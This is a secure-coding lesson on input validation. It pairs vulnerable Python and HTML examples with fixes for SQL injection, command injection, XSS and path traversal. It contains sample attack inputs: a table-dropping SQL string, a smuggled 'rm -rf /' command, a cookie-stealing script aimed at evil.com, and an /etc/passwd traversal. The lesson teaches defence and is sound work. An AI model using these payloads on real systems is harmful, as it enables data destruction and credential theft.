# Lesson 07 — Input Validation

## What You'll Learn
How injection attacks work, how to prevent them, and the general principle that all external input must be validated before your code trusts it.

---

## 1. The Golden Rule

**Never trust input from outside your system.**

Every piece of data that enters from a user, an API, a file, or any other external source should be:
1. **Validated** — does it match the expected format?
2. **Sanitized / Escaped** — is it safe to use in SQL, HTML, shell commands?

---

## 2. SQL Injection

SQL injection is the most famous injection attack. If you build SQL strings by concatenating user input, an attacker can alter the query.

### Vulnerable Code

```python
# NEVER DO THIS
username = request.form['username']
query = f"SELECT * FROM users WHERE username = '{username}'"
db.execute(query)
```

If the user enters `' OR '1'='1`, the query becomes:
```sql
SELECT * FROM users WHERE username = '' OR '1'='1'
```
This returns all users — authentication bypassed.

If they enter `'; DROP TABLE users; --`, the table is gone.

### Fix: Parameterized Queries

```python
# CORRECT — the database driver handles escaping
username = request.form['username']
db.execute("SELECT * FROM users WHERE username = ?", (username,))

# With SQLAlchemy / psycopg2
db.execute(text("SELECT * FROM users WHERE username = :name"), {"name": username})
```

The database treats the parameter as **data**, never as SQL code.

---

## 3. Command Injection

Happens when user input is passed to a shell command.

```python
# VULNERABLE
filename = request.args.get('file')
os.system(f"cat {filename}")
# Input: "; rm -rf /"
```

### Fix: Avoid Shell=True, Use Argument Lists

```python
import subprocess

filename = request.args.get('file')
# Use a list — shell never interprets the filename
result = subprocess.run(["cat", filename], capture_output=True, text=True)
```

Even better: don't shell out at all. Use Python's file APIs directly.

---

## 4. Cross-Site Scripting (XSS)

If you display user input in HTML without escaping it, attackers can inject `<script>` tags.

```html
<!-- VULNERABLE: user input rendered directly -->
<p>Hello {{ username }}</p>

<!-- Attacker submits: <script>document.location='http://evil.com?c='+document.cookie</script> -->
```

### Fix: Always Escape HTML Output

Most template engines (Jinja2, Django templates) escape by default:
```html
<!-- Jinja2: auto-escaped -->
<p>Hello {{ username }}</p>

<!-- To render raw HTML intentionally (dangerous): -->
<p>{{ username | safe }}</p>  <!-- only do this for trusted content -->
```

For JavaScript contexts, JSON-encode data rather than embedding it directly in `<script>` tags.

---

## 5. Path Traversal

```python
# VULNERABLE
filename = request.args.get('file')
with open(f"/var/app/uploads/{filename}") as f:
    return f.read()

# Attacker requests: ?file=../../../etc/passwd
```

### Fix: Validate and Resolve Paths

```python
import os

BASE_DIR = "/var/app/uploads"

def safe_open(filename):
    # Resolve the path and check it's still inside BASE_DIR
    full_path = os.path.realpath(os.path.join(BASE_DIR, filename))
    if not full_path.startswith(BASE_DIR + os.sep):
        raise ValueError("Path traversal attempt detected")
    return open(full_path)
```

---

## 6. Validation with Pydantic

For FastAPI/Python backends, Pydantic validates data automatically:

```python
from pydantic import BaseModel, EmailStr, validator

class UserCreate(BaseModel):
    username: str
    email: EmailStr
    age: int

    @validator('username')
    def username_alphanumeric(cls, v):
        if not v.isalnum():
            raise ValueError('Username must be alphanumeric')
        if len(v) < 3 or len(v) > 30:
            raise ValueError('Username must be 3-30 characters')
        return v

    @validator('age')
    def age_valid(cls, v):
        if v < 13 or v > 120:
            raise ValueError('Age must be 13-120')
        return v
```

---

## 7. Run the Examples

```bash
pip install pydantic[email]
python main.py
```

---

## Expected Output

```
Parameterized query: safe — SQL injection blocked
Command injection: prevented — argument list used
XSS example: <script>alert(1)</script> → &lt;script&gt;alert(1)&lt;/script&gt;
Path traversal: blocked — path outside base directory
Pydantic validation: invalid email caught
Pydantic validation: short username caught
```

---

## Key Takeaways

- Use **parameterized queries** for all database operations — never string-format SQL
- Use **argument lists** (not `shell=True`) when calling subprocesses
- **Escape HTML** output in templates — most frameworks do this by default
- **Validate and sanitize** filenames before opening files
- Define explicit **schemas** (Pydantic, marshmallow, etc.) for all incoming data
- Whitelist acceptable input when possible — it's easier than blacklisting bad input
